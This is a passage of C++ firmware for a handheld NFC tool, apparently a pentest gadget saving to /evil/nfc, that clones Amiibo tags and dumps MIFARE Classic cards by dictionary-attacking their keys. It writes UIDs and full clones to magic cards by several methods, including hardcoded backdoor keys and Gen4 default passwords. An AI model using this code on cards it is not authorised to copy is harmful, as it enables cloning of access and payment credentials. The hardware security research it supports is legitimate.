        d.fillRect(0, H - 14, W, 14, 0x0841); d.setText(0x5AEB, 0x0841, 1.0f); d.text(4, H - 12, ";/. ENT=select BACK");
        d.flush(); draw = false;
      }
      board().input->update(); Nav n = board().input->next();
      if (n == Nav::BACK) { free(tag); return; }
      if (n == Nav::UP)   { if (sel > 0) sel--; draw = true; }
      if (n == Nav::DOWN) { if (sel < (int)files.size() - 1) sel++; draw = true; }
      if (n == Nav::SELECT) {
        if (!amiibo_load(tag, files[sel].c_str())) {
          d.fillRect(0, H - 28, W, 14, color::Black); d.setText(color::Red, color::Black, 1.0f); d.text(4, H - 28, "Load failed (bad dump)"); d.flush();
          delay(1200); draw = true; continue;
        }
        int act = 0; bool adraw = true; const char* acts[2] = { "Emulate", "Clone to tag" };
        while (true) {
          if (adraw) {
            d.clear(color::Black); d.fillRect(0, 0, W, 14, 0x0841); d.setText(0xFC00, 0x0841, 1.0f); d.text(2, 3, "Amiibo");
            char nm[40]; snprintf(nm, sizeof nm, "%.28s", tag->name); d.setText(color::Green, color::Black, 1.0f); d.text(4, 20, nm);
            String u = "UID "; char bb[4]; for (int i = 0; i < 7; i++) { snprintf(bb, sizeof bb, "%02X", tag->uid[i]); u += bb; }
            d.setText(color::White, color::Black, 1.0f); d.text(4, 34, u.c_str());
            for (int i = 0; i < 2; i++) { int y = 58 + i * 18;
              if (i == act) { d.fillRect(0, y, W, 16, 0x0010); d.setText(color::Green, 0x0010, 1.0f); } else d.setText(color::White, color::Black, 1.0f);
              d.text(10, y + 2, acts[i]); }
            d.fillRect(0, H - 14, W, 14, 0x0841); d.setText(0x5AEB, 0x0841, 1.0f); d.text(4, H - 12, ";/. ENT=run BACK");
            d.flush(); adraw = false;
          }
          board().input->update(); Nav n2 = board().input->next();
          if (n2 == Nav::BACK) break;
          if (n2 == Nav::UP)   { act = 0; adraw = true; }
          if (n2 == Nav::DOWN) { act = 1; adraw = true; }
          if (n2 == Nav::SELECT) {
            if (act == 0) {   // ---- EMULATE ----
              amiibo_emul_begin(tag);
              AmiiboStats stx = {0, 0, 0, 0}; bool run = true; unsigned long ld = 0;
              while (run) {
                int ev = amiibo_service_once(tag, true, &stx, 60);
                if (ev || millis() - ld > 250) { ld = millis();
                  d.clear(color::Black); d.fillRect(0, 0, W, 14, 0x0841); d.setText(0xFC00, 0x0841, 1.0f); d.text(2, 3, "Amiibo EMULATE");
                  char nm[40]; snprintf(nm, sizeof nm, "%.28s", tag->name); d.setText(color::Green, color::Black, 1.0f); d.text(4, 20, nm);
                  String u = "UID "; char bb[4]; for (int i = 0; i < 7; i++) { snprintf(bb, sizeof bb, "%02X", tag->uid[i]); u += bb; }
                  d.setText(color::White, color::Black, 1.0f); d.text(4, 34, u.c_str());
                  char l[32]; d.setText(color::Cyan, color::Black, 1.0f);
                  snprintf(l, sizeof l, "Reads : %lu", (unsigned long)stx.reads); d.text(4, 54, l);
                  snprintf(l, sizeof l, "Writes: %lu", (unsigned long)stx.writes); d.text(4, 70, l);
                  snprintf(l, sizeof l, "PwdAuth: %lu", (unsigned long)stx.pwd); d.text(4, 86, l);
                  d.setText(0x8410, color::Black, 1.0f); d.text(4, 104, stx.reads ? "Reader active" : "Present to reader...");
                  d.fillRect(0, H - 14, W, 14, 0x0841); d.setText(0x5AEB, 0x0841, 1.0f); d.text(4, H - 12, "BACK=stop"); d.flush();
                }
                board().input->update(); if (board().input->next() == Nav::BACK) run = false;
              }
              amiibo_emul_end(); adraw = true;
            } else {          // ---- CLONE (untested HW) ----
              d.clear(color::Black); d.fillRect(0, 0, W, 14, 0x0841); d.setText(0xFC00, 0x0841, 1.0f); d.text(2, 3, "Amiibo CLONE");
              d.setText(color::Yellow, color::Black, 1.0f); d.text(8, 44, "Place NTAG215 (magic)...");
              d.fillRect(0, H - 14, W, 14, 0x0841); d.setText(0x5AEB, 0x0841, 1.0f); d.text(4, H - 12, "BACK=cancel"); d.flush();
              CardInfo c = {}; bool cancel = false;
              while (!c.valid) { board().input->update(); if (board().input->next() == Nav::BACK) { cancel = true; break; }
                c = activate(); if (!c.valid) delay(150); }
              if (!cancel) {
                int fail = 0; int ok = amiibo_clone_write(tag, true, &fail);
                d.clear(color::Black); d.fillRect(0, 0, W, 14, 0x0841); d.setText(0xFC00, 0x0841, 1.0f); d.text(2, 3, "Amiibo CLONE");
                char l[32]; d.setText(color::Green, color::Black, 1.0f); snprintf(l, sizeof l, "Pages OK  : %d", ok); d.text(4, 24, l);
                d.setText(fail ? color::Red : color::White, color::Black, 1.0f); snprintf(l, sizeof l, "Pages fail: %d", fail); d.text(4, 40, l);
                d.setText(0x8410, color::Black, 1.0f); d.text(4, 62, fail ? "UID not writable? ->" : "Written. Verify w/ PM3");
                if (fail) d.text(4, 76, "valid amiibo needs magic");
                d.fillRect(0, H - 14, W, 14, 0x0841); d.setText(0x5AEB, 0x0841, 1.0f); d.text(4, H - 12, "any key"); d.flush();
                while (true) { board().input->update(); Nav n3 = board().input->next(); if (n3 == Nav::BACK || n3 == Nav::SELECT) break; delay(10); }
              }
              adraw = true;
            }
          }
          delay(10);
        }
        draw = true;
      }
      delay(10);
    }
  }

  Tick modeAmiibo(Context& ctx) {
    using namespace nfc_hat;
    Display& d = view_.over(ctx.display);
    [[maybe_unused]] const int W = d.width(), H = d.height();
    int sel = 0; bool draw = true;
    const char* items[3] = { "Read tag -> dump", "Emulate from file", "Clone from file" };
    while (true) {
      if (draw) {
        d.clear(color::Black); d.fillRect(0, 0, W, 14, 0x0841);
        d.setText(0xFC00, 0x0841, 1.0f); d.text(2, 3, "Amiibo (NTAG215)");
        for (int i = 0; i < 3; i++) { int y = 30 + i * 20;
          if (i == sel) { d.fillRect(0, y, W, 18, 0x0010); d.setText(color::Green, 0x0010, 1.0f); } else d.setText(color::White, color::Black, 1.0f);
          d.text(10, y + 3, items[i]); }
        d.fillRect(0, H - 14, W, 14, 0x0841); d.setText(0x5AEB, 0x0841, 1.0f); d.text(4, H - 12, ";/. ENT  BACK=menu");
        d.flush(); draw = false;
      }
      board().input->update(); Nav n = board().input->next();
      if (n == Nav::BACK) { cmd(NFC_CMD_STOP_ALL); state_ = MENU; dirty_ = true; return Tick::CONTINUE; }
      if (n == Nav::UP)   { sel = (sel - 1 + 3) % 3; draw = true; }
      if (n == Nav::DOWN) { sel = (sel + 1) % 3; draw = true; }
      if (n == Nav::SELECT) {
        if (sel == 0) amiiboReadDump(ctx);
        else          amiiboFileUi(ctx);   // Emulate/Clone both enter the file UI (per-file action menu)
        draw = true;
      }
      delay(10);
    }
  }

  static bool isClassic(uint8_t sak) { return sak == 0x08 || sak == 0x18 || sak == 0x09; }

  // MIFARE Classic read-all: dictionary auth each sector, read 4 blocks, dump to SD.
  Tick modeMifare(Context& ctx) {
    using namespace nfc_hat;
    Display& d = view_.over(ctx.display);
    [[maybe_unused]] const int W = d.width(), H = d.height();
    if (!mfBlocks_) { state_ = FOUND; dirty_ = true; return Tick::CONTINUE; }
    if (ctx.nav == Nav::BACK) { mf_auth_active = false; cmd(NFC_CMD_STOP_ALL); state_ = FOUND; dirty_ = true; return Tick::CONTINUE; }
    if (!mfStarted_) {
      mfStarted_ = true;
      int sectors = card_.sak == 0x18 ? 40 : (card_.sak == 0x09 ? 5 : 16);
      int ok = 0; int done = 0;
      for (int s = 0; s < sectors; s++) {
        // progress
        d.clear(color::Black); d.fillRect(0, 0, W, 14, 0x0841);
        d.setText(0xFC00, 0x0841, 1.0f); char l[40]; snprintf(l, sizeof l, "Reading sector %d/%d", s + 1, sectors); d.text(2, 3, l);
        int bw = (s + 1) * (W - 20) / sectors; d.fillRect(10, 22, W - 20, 8, 0x2104); d.fillRect(10, 22, bw, 8, color::Green);
        d.setText(color::Green, color::Black, 1.0f); snprintf(l, sizeof l, "Sectors OK: %d", ok); d.text(10, 38, l);
        d.setText(color::DarkGray, color::Black, 1.0f); d.text(4, H - 12, "BACK=abort"); d.flush();
        // reactivate between sectors
        mf_auth_active = false; cmd(NFC_CMD_STOP_ALL); delay(3);
        wr(NFC_MODE_DEF, 0x09); wr(NFC_BIT_RATE, 0x00); cmd(NFC_CMD_RESET_GAIN); cmd(NFC_CMD_CLEAR_FIFO);
        wr(NFC_OP_CTRL, 0x80 | 0x40 | 0x08); delay(5); cmd(NFC_CMD_FIELD_ON); delay(20);
        CardInfo rc = activate(); if (!rc.valid) continue;
        s_fast = true; bool auth = false;
        mfKeysEnsure(); int nk = (int)(g_mfKeys.size() / 6);
        for (int ki = 0; ki < nk && !auth; ki++) { auth = mifare_auth(rc, s * 4, &g_mfKeys[ki * 6]); if (!auth) { rc = activate(); if (!rc.valid) break; } }
        s_fast = false;
        if (!auth) continue;
        bool sok = true;
        for (int b = 0; b < 4; b++) { if (mifare_read_block(s * 4 + b, mfBlocks_[s * 4 + b]) <= 0) sok = false; }
        if (sok) ok++;
        done = s + 1;
        board().input->update(); if (board().input->next() == Nav::BACK) break;
      }
      mf_auth_active = false; cmd(NFC_CMD_STOP_ALL);
      mfSectorsOk_ = ok; mfSectorsTot_ = done;
      saveMfDump(ctx);
      dirty_ = true;
    }
    if (dirty_) {
      d.clear(color::Black); d.fillRect(0, 0, W, 14, 0x0841);
      d.setText(0xFC00, 0x0841, 1.0f); d.text(2, 3, "MIFARE Read-All"); char l[40];
      d.setText(color::Green, color::Black, 1.0f); snprintf(l, sizeof l, "Sectors read: %d/%d", mfSectorsOk_, mfSectorsTot_); d.text(10, 24, l);
      d.setText(color::White, color::Black, 1.0f); d.text(10, 44, mfSaved_ ? "Dump saved to SD" : "SD save failed");
      // first non-trailer block preview
      d.setText(color::Cyan, color::Black, 1.0f); String b = "Blk1: "; char h[4];
      for (int i = 0; i < 16; i++) { snprintf(h, sizeof h, "%02X", mfBlocks_[1][i]); b += h; if (b.length() > 44) break; }
      d.text(6, 64, b.c_str());
      d.setText(color::DarkGray, color::Black, 1.0f); d.text(4, H - 12, "BACK=menu"); d.flush();
      dirty_ = false;
    }
    return Tick::CONTINUE;
  }

  void saveMfDump(Context& ctx) {
    (void)ctx; char path[48]; snprintf(path, sizeof path, "/evil/nfc/mifare_%02X%02X%02X%02X.txt",
             card_.uid[0], card_.uid[1], card_.uid[2], card_.uid[3]);
    String out = "UID: "; char h[4];
    for (int i = 0; i < card_.uid_len; i++) { snprintf(h, sizeof h, "%02X ", card_.uid[i]); out += h; } out += "\n";
    int blocks = mfSectorsTot_ * 4;
    for (int b = 0; b < blocks; b++) { char line[64]; int p = snprintf(line, sizeof line, "Block %d:", b);
      for (int i = 0; i < 16; i++) p += snprintf(line + p, sizeof(line) - p, " %02X", mfBlocks_[b][i]); out += line; out += "\n"; }
    mfSaved_ = storage().writeText(path, out.c_str());
    { char np[48]; snprintf(np, sizeof np, "/evil/nfc/mifare_%02X%02X%02X%02X.nfc",
        card_.uid[0], card_.uid[1], card_.uid[2], card_.uid[3]);
      const char* sub = card_.sak == 0x18 ? "4K" : card_.sak == 0x09 ? "Mini" : "1K";
      storage().writeText(np, nfc_hat::flipperNfc(card_, true, (const uint8_t*)mfBlocks_, blocks, 16, sub).c_str()); }
  }

  // ===== Write Clone (V1 mode 5) & Write UID (V1 mode 6) — multi-method =====
  // Blocking file picker over /evil/nfc (any format nfc_load_any_dump handles).
  // Returns true + the full path on SELECT, false on BACK / empty.
  bool pickDumpFile(Context& ctx, const char* title, String& outPath) {
    using namespace nfc_hat;
    Display& d = view_.over(ctx.display);
    [[maybe_unused]] const int W = d.width(), H = d.height();
    String files[40]; int fc = 0;
    { fs::File dir = storage().open("/evil/nfc", "r", false);
      if (dir) {
        while (fs::File e = dir.openNextFile()) {
          if (!e.isDirectory() && fc < 40) {
            String nm = e.name(); String low = nm; low.toLowerCase();
            if (low.endsWith(".txt") || low.endsWith(".nfc") || low.endsWith(".bin") ||
                low.endsWith(".dump") || low.endsWith(".mfd") || low.endsWith(".eml") || low.endsWith(".mct"))
              files[fc++] = String("/evil/nfc/") + nm;
          }
          e.close();
        }
        dir.close();
      } }
    if (fc == 0) {
      d.clear(color::Black); d.fillRect(0, 0, W, 14, 0x0841);
      d.setText(0xFC00, 0x0841, 1.0f); d.text(2, 3, title);
      d.setText(color::Red, color::Black, 1.0f); d.text(10, 55, "No saved dumps found");
      d.flush(); delay(1800); return false;
    }
    int sel = 0, scroll = 0; bool redraw = true;
    while (true) {
      if (redraw) {
        int vis = (fc - scroll < 7) ? (fc - scroll) : 7;
        d.clear(color::Black); d.fillRect(0, 0, W, 14, 0x0841);
        d.setText(0xFC00, 0x0841, 1.0f); char hh[40]; snprintf(hh, sizeof hh, "%s (%d)", title, fc); d.text(2, 3, hh);
        for (int i = 0; i < vis; i++) { int idx = scroll + i; bool s = (idx == sel);
          d.setText(s ? color::Green : 0x03E0, color::Black, 1.0f);
          String fn = files[idx].substring(files[idx].lastIndexOf('/') + 1);
          if (fn.length() > 30) fn = fn.substring(0, 30);
          d.text(4, 18 + i * 14, ((s ? "> " : "  ") + fn).c_str()); }
        d.fillRect(0, H - 14, W, 14, 0x0841);
        d.setText(0x5AEB, 0x0841, 1.0f); d.text(4, H - 12, ";/. ENT=write BACK");
        d.flush(); redraw = false;
      }
      board().input->update(); Nav n = board().input->next();
      if (n == Nav::BACK) return false;
      else if (n == Nav::DOWN) { sel = (sel + 1) % fc; if (sel >= scroll + 7) scroll = sel - 6; if (sel < scroll) scroll = sel; redraw = true; }
      else if (n == Nav::UP)   { sel = (sel - 1 + fc) % fc; if (sel < scroll) scroll = sel; if (sel >= scroll + 7) scroll = sel - 6; redraw = true; }
      else if (n == Nav::SELECT) { outPath = files[sel]; return true; }
      delay(10);
    }
  }

  // Write Clone: load a saved dump, place target, write every block. Gen1 magic
  // backdoor if present, else encrypted Crypto1 (default key) per sector. V1 @53990.
  Tick modeWriteClone(Context& ctx) {
    using namespace nfc_hat;
    Display& d = view_.over(ctx.display);
    [[maybe_unused]] const int W = d.width(), H = d.height();
    String path;
    if (!pickDumpFile(ctx, "Write Clone", path)) { state_ = MENU; dirty_ = true; return Tick::CONTINUE; }
    uint8_t (*dump)[16] = (uint8_t(*)[16])malloc(64 * 16);
    if (!dump) { state_ = MENU; dirty_ = true; return Tick::CONTINUE; }
    uint8_t dump_uid[10]; int dump_uid_len = 0;
    int n_blocks = load_any_dump(path.c_str(), dump, 64, dump_uid, &dump_uid_len);
    if (n_blocks == 0) { free(dump);
      d.clear(color::Black); d.setText(color::Red, color::Black, 1.0f); d.text(10, 55, "No block data in file"); d.flush();
      delay(1800); state_ = MENU; dirty_ = true; return Tick::CONTINUE; }
    char l[48];
    d.clear(color::Black); d.fillRect(0, 0, W, 14, 0x0841); d.setText(0xFC00, 0x0841, 1.0f); d.text(2, 3, "Write Clone");
    d.setText(color::Yellow, color::Black, 1.0f); snprintf(l, sizeof l, "Blocks: %d", n_blocks); d.text(20, 50, l);
    d.text(20, 65, "Place target card..."); d.flush();
    NfcCardInfo target = {}; unsigned long scan_dl = millis() + 15000; bool cancel = false;
    while (millis() < scan_dl) {
      board().input->update(); if (board().input->next() == Nav::BACK) { cancel = true; break; }
      target = activate(); if (target.valid) break; delay(200);
    }
    if (!target.valid) { free(dump);
      if (!cancel) { d.clear(color::Black); d.setText(color::Red, color::Black, 1.0f); d.text(10, 55, "No card detected"); d.flush(); delay(1800); }
      state_ = MENU; dirty_ = true; return Tick::CONTINUE; }
    if (!blk0_has_uid(dump[0]) && dump_uid_len >= 4) build_block0(dump_uid, dump_uid_len, dump[0]);
    const uint8_t default_key[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
    int written = 0, failed = 0;
    bool use_magic = false; cmd(NFC_CMD_STOP_ALL); delay(5);
    if (magic_wakeup()) { use_magic = true; magic_halt(); }
    int consecutive_no_card = 0;
    for (int blk = 0; blk < n_blocks; blk++) {
      if (blk % 4 == 3) continue;                                  // skip sector trailers
      if (blk == 0 && !blk0_has_uid(dump[0])) continue;            // no UID in dump
      bool blk_ok = false; const char* fail_reason = "write";
      if (use_magic) {
        for (int retry = 0; retry < 3 && !blk_ok; retry++) {
          cmd(NFC_CMD_STOP_ALL); delay(3);
          if (!magic_wakeup()) { fail_reason = "no card"; continue; }
          if (magic_write_block(blk, dump[blk])) { blk_ok = true; written++; } else fail_reason = "magic NACK";
          magic_halt();
        }
      } else {
        const int MAX_RETRIES = 5; int sector = blk / 4; int first_block = sector * 4;
        for (int retry = 0; retry < MAX_RETRIES && !blk_ok; retry++) {
          mf_auth_active = false; cmd(NFC_CMD_STOP_ALL); delay(3);
          wr(NFC_MODE_DEF, 0x09); wr(NFC_BIT_RATE, 0x00); cmd(NFC_CMD_RESET_GAIN); cmd(NFC_CMD_CLEAR_FIFO);
          wr(NFC_OP_CTRL, 0x80 | 0x40 | 0x08); delay(5); cmd(NFC_CMD_FIELD_ON); delay(20);
          target = activate(); if (!target.valid) { fail_reason = "no card"; delay(50); continue; }
          if (!auth_crypto1(target, first_block, default_key)) { fail_reason = "auth"; delay(10); continue; }
          if (mifare_write_block(blk, dump[blk])) { blk_ok = true; written++; consecutive_no_card = 0; } else fail_reason = "write NACK";
        }
      }
      if (!blk_ok) { failed++;
        if (!strcmp(fail_reason, "no card")) { if (++consecutive_no_card >= 3) break; } else consecutive_no_card = 0; }
      int pct = (blk + 1) * 100 / n_blocks;
      d.clear(color::Black); d.fillRect(0, 0, W, 14, 0x0841); d.setText(0xFC00, 0x0841, 1.0f); d.text(2, 3, "Writing...");
      d.setText(color::Green, color::Black, 1.0f); snprintf(l, sizeof l, "Block %d / %d", blk, n_blocks); d.text(10, 30, l);
      d.fillRect(10, 50, W - 20, 12, 0x2104); d.fillRect(10, 50, pct * (W - 20) / 100, 12, color::Green);
      snprintf(l, sizeof l, "OK: %d  Fail: %d", written, failed); d.text(10, 70, l);
      if (!blk_ok) { d.setText(color::Yellow, color::Black, 1.0f); snprintf(l, sizeof l, "Last: %s", fail_reason); d.text(10, 85, l); }
      d.flush();
    }
    cmd(NFC_CMD_STOP_ALL); free(dump);
    d.clear(color::Black); d.fillRect(0, 0, W, 14, 0x0841); d.setText(0xFC00, 0x0841, 1.0f);
    d.text(2, 3, failed == 0 ? "Clone Complete!" : "Clone Partial");
    d.setText(color::Green, color::Black, 1.0f); snprintf(l, sizeof l, "Written: %d blocks", written); d.text(10, 30, l);
    if (failed > 0) { d.setText(color::Red, color::Black, 1.0f); snprintf(l, sizeof l, "Failed: %d blocks", failed); d.text(10, 45, l); }
    d.setText(color::Yellow, color::Black, 1.0f); d.text(10, 70, "BACK=menu"); d.flush();
    while (true) { board().input->update(); if (board().input->next() == Nav::BACK) break; delay(10); }
    state_ = MENU; dirty_ = true; return Tick::CONTINUE;
  }

  // Write UID: load a saved dump, rebuild block 0, write it to a magic card via
  // six methods in turn (encrypted Crypto1, Gen1 backdoor, Gen2 direct, auth+plain,
  // 0x64 backdoor keys, Gen4/GDM 0xCF). V1 @54214.
  Tick modeWriteUid(Context& ctx) {
    using namespace nfc_hat;
    Display& d = view_.over(ctx.display);
    [[maybe_unused]] const int W = d.width(), H = d.height();
    String path;
    if (!pickDumpFile(ctx, "Write UID", path)) { state_ = MENU; dirty_ = true; return Tick::CONTINUE; }
    uint8_t blk0[16] = {0}; uint8_t uid[10]; int uid_len = 0;
    uint8_t (*dump)[16] = (uint8_t(*)[16])malloc(4 * 16);
    if (!dump) { state_ = MENU; dirty_ = true; return Tick::CONTINUE; }
    int n_blks = load_any_dump(path.c_str(), dump, 4, uid, &uid_len);
    if (n_blks > 0 && blk0_has_uid(dump[0])) { memcpy(blk0, dump[0], 16); if (uid_len < 4) { memcpy(uid, blk0, 4); uid_len = 4; } }
    else if (uid_len >= 4) build_block0(uid, uid_len, blk0);
    free(dump);
    if (!blk0_has_uid(blk0)) {
      d.clear(color::Black); d.setText(color::Red, color::Black, 1.0f); d.text(10, 45, "No UID in source dump");
      d.setText(color::White, color::Black, 1.0f); d.text(10, 60, "(need a Block 0 or UID:)");
      d.setText(color::DarkGray, color::Black, 1.0f); d.text(4, H - 12, "BACK=menu"); d.flush();
      while (true) { board().input->update(); if (board().input->next() == Nav::BACK) break; delay(10); }
      state_ = MENU; dirty_ = true; return Tick::CONTINUE;
    }
    d.clear(color::Black); d.fillRect(0, 0, W, 14, 0x0841); d.setText(0xFC00, 0x0841, 1.0f); d.text(2, 3, "Write UID");
    { String u = "UID: "; char bb[4]; for (int i = 0; i < uid_len; i++) { snprintf(bb, sizeof bb, "%02X ", uid[i]); u += bb; }
      d.setText(color::Green, color::Black, 1.0f); d.text(10, 22, u.c_str()); }
    d.setText(color::Yellow, color::Black, 1.0f); d.text(10, 40, "Place magic card..."); d.flush();
    bool ok = false; const char* method = "";
    const uint8_t key[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
    // Method 0: encrypted Crypto1 write (default-keyed magic that supports std auth)
    for (int t = 0; t < 3 && !ok; t++) {
      cmd(NFC_CMD_STOP_ALL); delay(3);
      wr(NFC_MODE_DEF, 0x09); wr(NFC_BIT_RATE, 0x00); cmd(NFC_CMD_RESET_GAIN); cmd(NFC_CMD_CLEAR_FIFO);
      wr(NFC_OP_CTRL, 0x80 | 0x40 | 0x08); delay(5); cmd(NFC_CMD_FIELD_ON); delay(20);
      NfcCardInfo c = activate(); if (!c.valid) continue;
      if (!auth_crypto1(c, 0, key)) continue;
      if (mifare_write_block(0, blk0)) { ok = true; method = "encrypted"; }
    }
    // Method 1: Gen1 magic backdoor (WUPC + 0x43)
    for (int t = 0; t < 3 && !ok; t++) {
      cmd(NFC_CMD_STOP_ALL); delay(5);
      if (magic_wakeup()) { ok = magic_write_block(0, blk0); magic_halt(); if (ok) method = "Gen1 backdoor"; }
    }
    // Method 2: Gen2/CUID — activate + direct unencrypted write
    for (int t = 0; t < 3 && !ok; t++) {
      cmd(NFC_CMD_STOP_ALL); delay(3);
      wr(NFC_MODE_DEF, 0x09); wr(NFC_BIT_RATE, 0x00); cmd(NFC_CMD_RESET_GAIN); cmd(NFC_CMD_CLEAR_FIFO);
      wr(NFC_OP_CTRL, 0x80 | 0x40 | 0x08); delay(5); cmd(NFC_CMD_FIELD_ON); delay(20);
      NfcCardInfo c = activate(); if (!c.valid) continue;
      mf_auth_active = false; uint8_t cm[2] = {0xA0, 0x00}; int rx; uint8_t* r = transceive(cm, 2, &rx, 100);
      if (r && rx >= 1 && (r[0] & 0x0F) == 0x0A) { r = transceive(blk0, 16, &rx, 100);
        if (r && rx >= 1 && (r[0] & 0x0F) == 0x0A) { ok = true; method = "Gen2 direct"; } }
      if (!ok) delay(100);
    }
    // Method 3: auth then forced unencrypted write
    for (int t = 0; t < 3 && !ok; t++) {
      cmd(NFC_CMD_STOP_ALL); delay(3);
      wr(NFC_MODE_DEF, 0x09); wr(NFC_BIT_RATE, 0x00); cmd(NFC_CMD_RESET_GAIN); cmd(NFC_CMD_CLEAR_FIFO);
      wr(NFC_OP_CTRL, 0x80 | 0x40 | 0x08); delay(5); cmd(NFC_CMD_FIELD_ON); delay(20);
      NfcCardInfo c = activate(); if (!c.valid) continue;
      if (!auth_crypto1(c, 0, key)) continue;
      mf_auth_active = false; wr(NFC_ISO14443A, 0x00);
      uint8_t cm[2] = {0xA0, 0x00}; int rx; uint8_t* r = transceive(cm, 2, &rx, 100);
      if (r && rx >= 1 && (r[0] & 0x0F) == 0x0A) { r = transceive(blk0, 16, &rx, 100);
        if (r && rx >= 1 && (r[0] & 0x0F) == 0x0A) { ok = true; method = "auth+plain"; } }
      if (!ok) delay(100);
    }
    // Method 4: backdoor auth keys (0x64) — Fudan/Chinese clones
    { const uint8_t bd_keys[3][6] = { {0xA3,0x96,0xEF,0xA4,0xE2,0x4F}, {0xA3,0x16,0x67,0xA8,0xCE,0xC1}, {0x51,0x8B,0x33,0x54,0xE7,0x60} };
      for (int ki = 0; ki < 3 && !ok; ki++) {
        cmd(NFC_CMD_STOP_ALL); delay(3);
        wr(NFC_MODE_DEF, 0x09); wr(NFC_BIT_RATE, 0x00); cmd(NFC_CMD_RESET_GAIN); cmd(NFC_CMD_CLEAR_FIFO);
        wr(NFC_OP_CTRL, 0x80 | 0x40 | 0x08); delay(5); cmd(NFC_CMD_FIELD_ON); delay(20);
        NfcCardInfo c = activate(); if (!c.valid) continue;
        if (!auth_crypto1_cmd(c, 0, bd_keys[ki], 0x64)) continue;
        if (mifare_write_block(0, blk0)) { ok = true; method = "backdoor key"; }
      } }
    // Method 5: Gen4/GDM — 0xCF + password + 0xCD + block + data
    { const uint8_t gen4_pw[3][4] = { {0,0,0,0}, {0xA3,0x96,0xEF,0xA4}, {0x12,0x34,0x56,0x78} };
      for (int pi = 0; pi < 3 && !ok; pi++) {
        cmd(NFC_CMD_STOP_ALL); delay(3);
        wr(NFC_MODE_DEF, 0x09); wr(NFC_BIT_RATE, 0x00); wr(NFC_ISO14443A, 0x00);
        cmd(NFC_CMD_RESET_GAIN); cmd(NFC_CMD_CLEAR_FIFO); wr(NFC_OP_CTRL, 0x80 | 0x40 | 0x08); delay(5); cmd(NFC_CMD_FIELD_ON); delay(20);
        NfcCardInfo c = activate(); if (!c.valid) continue;
        uint8_t g4[23]; g4[0] = 0xCF; memcpy(g4 + 1, gen4_pw[pi], 4); g4[5] = 0xCD; g4[6] = 0x00; memcpy(g4 + 7, blk0, 16);
        int rx; uint8_t* r = transceive(g4, 23, &rx, 100);
        if (r && rx >= 2) { ok = true; method = "Gen4/GDM"; }
      } }
    cmd(NFC_CMD_STOP_ALL);
    d.clear(color::Black); d.fillRect(0, 0, W, 14, 0x0841); d.setText(0xFC00, 0x0841, 1.0f); d.text(2, 3, "Write UID");
    if (ok) {
      d.setText(color::Green, color::Black, 1.0f); d.text(10, 40, "UID written!");
      String u; char bb[4]; for (int i = 0; i < uid_len; i++) { snprintf(bb, sizeof bb, "%02X ", uid[i]); u += bb; }
      d.setText(color::White, color::Black, 1.0f); d.text(10, 56, u.c_str());
      char mm[40]; snprintf(mm, sizeof mm, "via %s", method); d.setText(color::Cyan, color::Black, 1.0f); d.text(10, 74, mm);
    } else {
      d.setText(color::Red, color::Black, 1.0f); d.text(10, 40, "Write failed!");
      d.setText(color::White, color::Black, 1.0f); d.text(10, 56, "Not a Gen1 magic card?");
      d.text(10, 72, "Try a Gen1a/UID card");
    }
    d.setText(color::DarkGray, color::Black, 1.0f); d.text(4, H - 12, "BACK=menu"); d.flush();
    while (true) { board().input->update(); if (board().input->next() == Nav::BACK) break; delay(10); }
    state_ = MENU; dirty_ = true; return Tick::CONTINUE;
  }

  // Read Tag auto-analysis (V1 ino:53144-53165): for Ultralight/NTAG read 64
  // pages and parse the NDEF record; for MIFARE Classic run the dictionary
  // read-all. Fills the members drawFound()/saveTag()/exportFlipperFound() read.
  void analyzeTag(Context& ctx) {
    using namespace nfc_hat;
    ulNdefKind_ = 0; ulNdef_[0] = 0; ulPages_ = 0; ulTypeName_ = nullptr;
    mfSectorsOk_ = 0; mfCardSectors_ = 0;
    if (card_.sak == 0x00 && ulBuf_) {
      ulPages_ = ul_read_pages(ulBuf_, 64);
      if (ulPages_ >= 5) ulNdefKind_ = parse_ndef(ulBuf_, ulPages_, ulNdef_, sizeof ulNdef_);
      // Identify the exact Ultralight/NTAG variant (NTAG213/215/216, UL EV1 MF0UL11/21, UL-C, ...)
      // AFTER the page read: a GET_VERSION NAK on a classic MF0ICU1 can't then disturb the NDEF.
      uint8_t ver[8]; int vn = ul_get_version(ver);
      ulTypeName_ = (vn >= 7) ? ul_identify(ver, vn).name : ul_identify_legacy().name;
    } else if (isClassic(card_.sak) && mfBlocks_) {
      runMifareReadAll(ctx);
    }
  }

  // Blocking MIFARE Classic read-all with the V1 progress screen (ino: the
  // nfc_mifare_read_all body): dictionary-auth each sector, read its 4 blocks
  // into mfBlocks_, show "Reading sector x/y" + a progress bar, BACK aborts.
  void runMifareReadAll(Context& ctx) {
    using namespace nfc_hat;
    Display& d = view_.over(ctx.display);
    [[maybe_unused]] const int W = d.width(), H = d.height();
    int sectors = card_.sak == 0x18 ? 40 : (card_.sak == 0x09 ? 5 : 16);
    mfCardSectors_ = sectors;
    memset(mfBlocks_, 0, (size_t)sectors * 4 * 16);
    int ok = 0;
    for (int s = 0; s < sectors; s++) {
      d.clear(color::Black); d.fillRect(0, 0, W, 14, 0x0841);
      d.setText(0xFC00, 0x0841, 1.0f); char l[40]; snprintf(l, sizeof l, "Reading sector %d/%d", s + 1, sectors); d.text(2, 3, l);
      int bw = (s + 1) * (W - 20) / sectors; d.fillRect(10, 22, W - 20, 8, 0x2104); d.fillRect(10, 22, bw, 8, color::Green);
      d.setText(color::Green, color::Black, 1.0f); snprintf(l, sizeof l, "Sectors OK: %d", ok); d.text(10, 38, l);
      d.setText(color::DarkGray, color::Black, 1.0f); d.text(4, H - 12, "BACK=abort"); d.flush();
      mf_auth_active = false; cmd(NFC_CMD_STOP_ALL); delay(3);
      wr(NFC_MODE_DEF, 0x09); wr(NFC_BIT_RATE, 0x00); cmd(NFC_CMD_RESET_GAIN); cmd(NFC_CMD_CLEAR_FIFO);
      wr(NFC_OP_CTRL, 0x80 | 0x40 | 0x08); delay(5); cmd(NFC_CMD_FIELD_ON); delay(20);
      CardInfo rc = activate(); if (!rc.valid) continue;
      s_fast = true; bool auth = false;
      mfKeysEnsure(); int nk = (int)(g_mfKeys.size() / 6);
      for (int ki = 0; ki < nk && !auth; ki++) { auth = mifare_auth(rc, s * 4, &g_mfKeys[ki * 6]); if (!auth) { rc = activate(); if (!rc.valid) break; } }
      s_fast = false;
      if (!auth) continue;
      bool sok = true;
      for (int b = 0; b < 4; b++) { if (mifare_read_block(s * 4 + b, mfBlocks_[s * 4 + b]) <= 0) sok = false; }
      if (sok) ok++;
